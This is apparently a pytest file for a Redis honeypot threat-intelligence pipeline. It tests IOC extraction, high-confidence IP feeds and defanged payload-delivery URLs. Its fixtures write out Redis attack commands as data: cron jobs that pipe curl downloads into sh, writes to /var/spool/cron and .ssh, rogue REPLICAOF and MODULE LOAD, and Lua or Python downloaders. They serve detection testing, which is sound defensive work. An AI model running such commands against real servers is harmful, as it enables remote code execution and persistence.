from datetime import timedelta
import csv
import gzip
import hashlib
import json
from unittest.mock import Mock

from conftest import TARGET
from scripts.common import empty_state
from scripts.export_feeds import export, validate
from scripts.extract_iocs import extract
from scripts.redis_events import redis_delivery_urls
from scripts.render_site import render
from test_fetch_drive import drive

SAMPLE = "a" * 64
ADDRESS = "8.8.4.4"


def event(cmd, *args, source=ADDRESS, session="redis-a", second=0, **fields):
    return {
        "timestamp": f"{TARGET}T23:58:{second:02}Z", "service": "redis-decoy",
        "sensor": "redis-decoy-sg", "src_ip": source, "session_id": session,
        "cmd": cmd, "args": list(args), **fields,
    }


def archive(directory, events, stream="redis-decoy-sg"):
    path = directory / f"{stream}-{TARGET}.jsonl.gz"
    with gzip.open(path, "wt") as handle:
        for row in events:
            handle.write(json.dumps(row) + "\n")


def build(tmp_path, events, *, receipts=(), allowlist=None):
    logs = tmp_path / "logs"
    logs.mkdir()
    archive(logs, events)
    if receipts:
        archive(logs, receipts, "fetched-payloads-sg")
    state = empty_state()
    assert extract(TARGET, logs, state, **({"allowlist": allowlist} if allowlist else {}))
    assert state["days"][str(TARGET)]["hygiene"]["parse_errors"] == 0
    return state


def ip_entries(directory, window):
    return {line for line in (directory / f"high-confidence-ips-{window}.txt").read_text().splitlines()
            if line and not line.startswith("#")}


def test_redis_noise_and_hygiene_never_qualify(tmp_path):
    recon = [event(cmd, *args, attack_tag="redis-lua-rce") for cmd, args in (
        ("PING", []), ("INFO", []), ("KEYS", ["*"]), ("SCAN", ["0"]), ("CLIENT", ["LIST"]),
        ("CONFIG", ["GET", "*"]), ("AUTH", ["test"]), ("AUTH", ["test"]),
    )]
    excluded = ["127.0.0.1", "10.0.0.1", "100.64.0.1", "31.57.224.221", "45.45.219.202", "1.1.1.1"]
    malicious = "package.loadlib"
    allowlist = tmp_path / "scanners.txt"
    allowlist.write_text("1.1.1.1/32\n")
    rows = recon + [event("EVAL", malicious, source=address, session=address) for address in excluded]
    rows += [event("EVAL", malicious, source="8.8.8.8", session="validation"),
             event("SET", "DASHBOARD_VALIDATION_test", "dummy", source="8.8.8.8", session="validation"),
             event("EVAL", malicious, source="9.9.9.9", validation=True)]
    state = build(tmp_path, rows, allowlist=allowlist)
    export(state, TARGET, tmp_path / "feeds")
    assert ip_entries(tmp_path / "feeds", "24h") == ip_entries(tmp_path / "feeds", "7d") == set()


def test_redis_high_confidence_pairs_and_window(tmp_path):
    a, b, c, d, e = "8.8.4.4", "1.1.1.1", "9.9.9.9", "4.2.2.2", "8.8.8.8"
    rows = [
        # Log/batch order can be different from command order.
        event("SET", "task", "*/2 * * * * curl http://103.153.68.126/stage.sh | sh", source=a, second=1),
        event("CONFIG", "SET", "dir", "/var/spool/cron", source=a),
        event("CONFIG", "SET", "dir", "/home/root/.ssh", source=b),
        event("SET", "key", "ssh-ed25519 AAAA fixture", source=b, second=1),
        event("CONFIG", "SET", "dbfilename", "module.so", source=c),
        event("REPLICAOF", "208.67.222.222", "6379", source=c, second=1),
        event("EVAL", "string.rep('a', 20); collectgarbage()", "0", source=d),
        event("CONFIG", "SET", "dir", "/etc/cron.d", source="4.2.2.3", session="other"),
        event("SET", "task", "curl https://103.153.68.126/other.sh", source="4.2.2.3"),
        event("REPLICAOF", "10.0.0.1", "6379", source="4.2.2.4"),
        event("MODULE", "LOAD", "test.so", source="4.2.2.4", second=1),
        event("EVAL", "string.rep('a', 20)", "0", source="4.2.2.5", attack_tag="redis-lua-rce"),
    ]
    receipt = {
        "eventid": "cowrie.payload.capture", "source_type": "redis-inline", "sensor": "redis-decoy-sg",
        "src_ip": e, "session_id": "inline", "timestamp": f"{TARGET}T23:59:00Z",
        "sha256": SAMPLE, "size_bytes": 64, "capture_status": "complete",
    }
    state = build(tmp_path, rows, receipts=[receipt])
    expected = {a, b, c, d, e}
    for offset, short, long in ((0, expected, expected), (1, set(), expected), (7, set(), set())):
        out = tmp_path / f"offset-{offset}"
        export(state, TARGET + timedelta(days=offset), out)
        assert ip_entries(out, "24h") == short
        assert ip_entries(out, "7d") == long
    assert state["ips"][c]["tags"] == ["redis-module"]


def test_redis_payload_delivery_and_manifest(tmp_path):
    commands = (
        "curl http://103.153.68.126/drop.sh | sh ; busybox wget http://127.0.0.1/private.sh ; "
        "wget http://10.0.0.1/private.sh ; wget http://31.57.224.221/self.sh ; "
        "wget http://45.45.219.202/self.sh ; wget http://example.invalid/test.sh ; "
        "wget http://test.example.com/test.sh ; wget http://foo.local/test.sh ; "
        "wget http://foo.internal/test.sh ; echo http://103.153.68.126/not-download.sh"
    )
    rows = [event("CONFIG", "SET", "dir", "/var/spool/cron"),
            event("SET", "task", "*/2 * * * * " + commands, second=1),
            event("AUTH", "http://103.153.68.126/secret", second=2)]
    state = build(tmp_path, rows)
    dist = tmp_path / "dist"
    feeds = dist / "feeds"
    manifest = export(state, TARGET, feeds)
    render(manifest, dist / "index.html")
    validate(dist)
    row, = json.loads((feeds / "payload-delivery-7d.json").read_text())["items"]
    assert row["url_defanged"] == "hxxp://103.153.68[.]126/drop.sh"
    assert row["outcomes"] == ["attempted"] and row["services"] == ["redis-decoy"] and row["sha256"] == []
    with (feeds / "payload-delivery-7d.csv").open(newline="") as stream:
        row, = csv.DictReader(stream)
    assert (row["services"], row["outcomes"]) == ("redis-decoy", "attempted")
    for item in manifest["feeds"]:
        data = (dist / item["path"]).read_bytes()
        assert hashlib.sha256(data).hexdigest() == item["sha256"]
        assert len(data) == item["bytes"]
        if item["format"] == "txt":
            count = sum(bool(line) and not line.startswith("#") for line in data.decode().splitlines())
        elif item["format"] == "csv":
            count = len(list(csv.DictReader(data.decode().splitlines())))
        else:
            count = len(json.loads(data)["items"])
        assert count == item["count"]
    html = (dist / "index.html").read_text()
    assert "Redis downloader URLs" in html and "redis-abusers-7d" not in html
    assert html.count('<tr><th scope="row">') == len(manifest["feeds"])


def test_redis_explicit_urls_inside_download_commands_only():
    def urls(cmd, *args):
        return {url for _, url in redis_delivery_urls(cmd, args, set())}

    assert urls("SYSTEM.EXEC", "python3 -c 'import urllib.request; "
                'urllib.request.urlretrieve("http://103.153.68.126/python.sh", "out")\'') == {
        "hxxp://103.153.68[.]126/python.sh"
    }
    assert urls("EVAL", 'os.execute("wget -q http://103.153.68.126/lua.sh")', "0") == {
        "hxxp://103.153.68[.]126/lua.sh"
    }
    assert not urls("SET", "task", "curl -H 'X-Test: http://103.153.68.126/header.sh' 103.153.68.126/schemeless.sh")
    assert not urls("EVAL", 'return "wget http://103.153.68.126/text.sh"', "0")


def test_drive_discovers_actual_redis_archive_pattern(tmp_path):
    from datetime import date

    name = "redis-decoy-sg-20261204T181128Z-s00000000001796407821-o000000000000-25973c6eefaf0b80.jsonl.gz"
    remote = drive()
    remote.list = Mock(side_effect=[[], [{"id": "redis", "name": name}]])
    remote.download = Mock()
    closed_day = date(2026, 12, 4)
    remote.fetch(closed_day, tmp_path / "logs", tmp_path / "ioc_state.json")
    assert remote.download.call_args.args[1].name == f"redis-decoy-sg-{closed_day}-{name}"
    assert "redis-decoy-sg-20261204T" in remote.list.call_args.args[0]
